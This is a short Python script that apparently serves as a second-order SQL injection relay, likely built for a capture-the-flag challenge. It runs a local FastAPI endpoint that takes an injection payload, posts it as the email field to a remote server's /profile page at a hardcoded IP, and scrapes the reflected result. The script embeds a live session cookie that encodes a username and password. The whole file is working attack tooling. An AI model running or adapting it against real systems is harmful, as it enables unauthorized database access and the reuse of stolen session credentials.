import uvicorn
from fastapi import FastAPI, Request, Response, status, UploadFile, Form, File, WebSocket
import requests
from bs4 import BeautifulSoup

app = FastAPI()
url = "http://159.89.161.185:5007"

# create route with payload parameter to send SQLi payload

COOKIE = "eyJ1c2VyIjogeyJ1aWQiOiAxNDE4LCAidXNlcm5hbWUiOiAibWNpbnR5cmVlIiwgImVtYWlsIjogIiIsICJwYXNzd29yZCI6ICJ1c2VyIn19.ZG30sA.esHwhrFb-rYsfAQ9rFBS21rffPE"
@app.get("/")
async def root(payload: str):
   r = requests.post(url+"/profile", cookies = {"session": COOKIE}, data = {"username": "mcintyree", "password": "test", "email": payload})
   r = requests.get(url+"/profile", cookies = {"session": COOKIE})
   soup = BeautifulSoup(r.text, 'html.parser')
   print("Payload: " + payload)
   print("SQLi Result: " + soup.find("input", {"name": "email"})['placeholder'])
   return r.text

if __name__ == '__main__':
   uvicorn.run("app:app", host="0.0.0.0", port=8000, reload=True)